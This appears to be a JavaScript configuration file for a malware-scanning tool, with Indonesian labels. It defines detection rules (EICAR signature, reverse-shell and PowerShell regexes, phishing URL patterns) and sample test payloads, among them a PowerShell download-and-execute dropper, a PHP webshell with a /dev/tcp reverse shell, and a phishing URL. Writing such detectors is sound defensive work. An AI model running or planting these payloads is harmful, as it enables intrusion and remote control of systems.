export const RULE_CATEGORIES = [
  { value: 'signature', label: 'Signature / Hash' },
  { value: 'script', label: 'Skrip & Payload' },
  { value: 'heuristic', label: 'Heuristik' },
  { value: 'file_metadata', label: 'Metadata Berkas' },
  { value: 'url_phishing', label: 'URL & Phishing' }
]

export const CONDITION_TYPES = [
  {
    value: 'regex',
    label: 'Regex Pattern',
    hint: 'Pencocokan ekspresi reguler pada konten berkas, skrip, atau URL (case-insensitive).'
  },
  {
    value: 'contains',
    label: 'Exact Substring',
    hint: 'Mendeteksi potongan teks/signature tertentu di dalam payload.'
  },
  {
    value: 'hash_match',
    label: 'SHA-256 Hash Match',
    hint: 'Mencocokkan hash SHA-256 berkas terhadap daftar hash berbahaya (pisahkan dengan koma).'
  },
  {
    value: 'extension',
    label: 'Ekstensi Berbahaya',
    hint: 'Daftar ekstensi file berisiko dipisahkan koma, mis. .exe,.bat,.ps1,.vbs,.scr'
  },
  {
    value: 'double_extension',
    label: 'Double Extension Spoofing',
    hint: 'Mendeteksi penyamaran ekstensi ganda seperti invoice.pdf.exe atau foto.jpg.js'
  },
  {
    value: 'entropy_gt',
    label: 'Shannon Entropy > Ambang',
    hint: 'Mendeteksi file/payload terenkripsi atau ter-obfuscate (nilai 0.0 - 8.0, biasanya 7.2).'
  },
  {
    value: 'magic_mismatch',
    label: 'Header / Magic Bytes Mismatch',
    hint: 'Mendeteksi file berekstensi dokumen/gambar namun header aslinya executable (MZ/ELF).'
  },
  {
    value: 'file_size_gt',
    label: 'Ukuran File > Ambang (MB)',
    hint: 'Menandai berkas yang melebihi batas ukuran tertentu dalam megabyte.'
  }
]

export const DEFAULT_RULES = [
  {
    id: 'rule-eicar-sig',
    code: 'SIG-001',
    name: 'EICAR Standard Anti-Virus Test Signature',
    description:
      'Mendeteksi string standar EICAR yang digunakan secara internasional untuk menguji mesin pendeteksi malware.',
    category: 'signature',
    condition_type: 'contains',
    pattern: 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*',
    severity: 'critical',
    weight: 100,
    action: 'block',
    enabled: true,
    is_system: true
  },
  {
    id: 'rule-eicar-hash',
    code: 'SIG-002',
    name: 'Known Malware SHA-256 Blocklist (EICAR)',
    description:
      'Mencocokkan sidik jari kriptografi SHA-256 terhadap daftar hash malware yang sudah terkonfirmasi.',
    category: 'signature',
    condition_type: 'hash_match',
    pattern: '275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f',
    severity: 'critical',
    weight: 100,
    action: 'block',
    enabled: true,
    is_system: true
  },
  {
    id: 'rule-ps-encoded',
    code: 'SCR-101',
    name: 'Obfuscated PowerShell Execution',
    description:
      'Mendeteksi perintah PowerShell tersembunyi menggunakan -EncodedCommand, DownloadString, atau Invoke-Expression (IEX).',
    category: 'script',
    condition_type: 'regex',
    pattern: '(powershell|pwsh).*(-enc|-encodedcommand|invoke-expression|\\biex\\b|downloadstring|bypass)',
    severity: 'high',
    weight: 55,
    action: 'quarantine',
    enabled: true,
    is_system: true
  },
  {
    id: 'rule-js-obfuscated',
    code: 'SCR-102',
    name: 'JavaScript Dynamic Eval / Base64 Dropper',
    description:
      'Mendeteksi pola eval(atob(...)), Function(unescape(...)), atau injeksi skrip dinamis yang umum dipakai dropper JS.',
    category: 'script',
    condition_type: 'regex',
    pattern: '(eval\\s*\\(\\s*(atob|unescape|decodeuricomponent)|new\\s+function\\s*\\(|document\\.write\\s*\\(\\s*unescape)',
    severity: 'high',
    weight: 45,
    action: 'quarantine',
    enabled: true,
    is_system: true
  },
  {
    id: 'rule-reverse-shell',
    code: 'SCR-103',
    name: 'Reverse Shell / Remote Code Execution Payload',
    description:
      'Mendeteksi percobaan koneksi reverse shell (/dev/tcp, nc -e, bash -i) atau webshell PHP berbahaya.',
    category: 'script',
    condition_type: 'regex',
    pattern: '(/dev/tcp/|\\bnc\\s+-e\\b|bash\\s+-i\\s+>&|cmd\\.exe\\s+/c|system\\s*\\(\\s*\\$_(get|post|request)|shell_exec\\s*\\()',
    severity: 'critical',
    weight: 70,
    action: 'block',
    enabled: true,
    is_system: true
  },
  {
    id: 'rule-double-ext',
    code: 'META-201',
    name: 'Double Extension File Spoofing',
    description:
      'Mendeteksi nama berkas yang menyamarkan skrip atau executable sebagai dokumen (contoh: tagihan.pdf.exe).',
    category: 'file_metadata',
    condition_type: 'double_extension',
    pattern: '\\.(pdf|docx?|xlsx?|png|jpe?g|txt)\\.(exe|scr|bat|cmd|vbs|js|ps1|hta|msi|jar)$',
    severity: 'high',
    weight: 60,
    action: 'quarantine',
    enabled: true,
    is_system: true
  },
  {
    id: 'rule-danger-ext',
    code: 'META-202',
    name: 'High-Risk Executable File Extension',
    description:
      'Menandai unggahan berkas berekstensi executable/script yang berpotensi menjalankan kode berbahaya secara langsung.',
    category: 'file_metadata',
    condition_type: 'extension',
    pattern: '.exe,.dll,.scr,.bat,.cmd,.vbs,.ps1,.hta,.msi,.pif,.com',
    severity: 'medium',
    weight: 30,
    action: 'alert',
    enabled: true,
    is_system: true
  },
  {
    id: 'rule-magic-mismatch',
    code: 'HEU-301',
    name: 'File Header / Magic Bytes Spoofing',
    description:
      'Mendeteksi ketidaksesuaian antara ekstensi dokumen/gambar dengan header biner asli (mis. header PE "MZ" di dalam file .pdf).',
    category: 'heuristic',
    condition_type: 'magic_mismatch',
    pattern: 'MZ,ELF,SHEBANG',
    severity: 'critical',
    weight: 75,
    action: 'block',
    enabled: true,
    is_system: true
  },
  {
    id: 'rule-high-entropy',
    code: 'HEU-302',
    name: 'High Shannon Entropy (Packed / Encrypted Payload)',
    description:
      'Mendeteksi entropi byte sangat tinggi (> 7.25) pada file non-media yang mengindikasikan packer, crypter, atau ransomware payload.',
    category: 'heuristic',
    condition_type: 'entropy_gt',
    pattern: '7.25',
    severity: 'medium',
    weight: 28,
    action: 'alert',
    enabled: true,
    is_system: true
  },
  {
    id: 'rule-phishing-url',
    code: 'URL-401',
    name: 'Suspicious Phishing / Credential Harvesting URL',
    description:
      'Mendeteksi pola URL phishing berbasis IP langsung, punycode (xn--), atau umpan verifikasi login/akun pada domain berisiko.',
    category: 'url_phishing',
    condition_type: 'regex',
    pattern: '(https?://\\d{1,3}(?:\\.\\d{1,3}){3}|xn--[a-z0-9-]+|https?://[^\\s]*(login|verify|secure|wallet|update-account)[^\\s]*\\.(tk|ml|ga|cf|gq|xyz|top))',
    severity: 'high',
    weight: 50,
    action: 'quarantine',
    enabled: true,
    is_system: true
  }
]

export const SAMPLE_TEST_PAYLOADS = [
  {
    id: 'sample-eicar',
    label: 'EICAR Test Signature',
    targetType: 'payload',
    targetName: 'eicar-test.txt',
    content: 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*',
    badge: 'Kritis'
  },
  {
    id: 'sample-powershell',
    label: 'PowerShell Dropper',
    targetType: 'payload',
    targetName: 'invoice_2026.pdf.ps1',
    content:
      'powershell.exe -NoP -NonI -W Hidden -ExecutionPolicy Bypass -EncodedCommand JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0AA==; IEX (New-Object Net.WebClient).DownloadString("http://198.51.100.42/stage2.ps1")',
    badge: 'Berbahaya'
  },
  {
    id: 'sample-webshell',
    label: 'PHP Webshell + Reverse Shell',
    targetType: 'payload',
    targetName: 'upload_handler.php',
    content:
      '<?php if(isset($_GET["cmd"])) { system($_GET["cmd"]); } // fallback: bash -i >& /dev/tcp/10.0.0.8/4444 0>&1 ?>',
    badge: 'Kritis'
  },
  {
    id: 'sample-phishing',
    label: 'URL Phishing',
    targetType: 'url',
    targetName: 'URL Pemeriksaan',
    content: 'http://secure-verify-google-login.xyz/auth/session?redirect=http://192.0.2.55/harvest',
    badge: 'Mencurigakan'
  },
  {
    id: 'sample-clean',
    label: 'Skrip Aman (Clean)',
    targetType: 'payload',
    targetName: 'laporan_keuangan.json',
    content:
      '{\n  "aplikasi": "SentinelGuard",\n  "status": "normal",\n  "catatan": "Dokumen konfigurasi rutin tanpa perintah berbahaya."\n}',
    badge: 'Aman'
  }
]

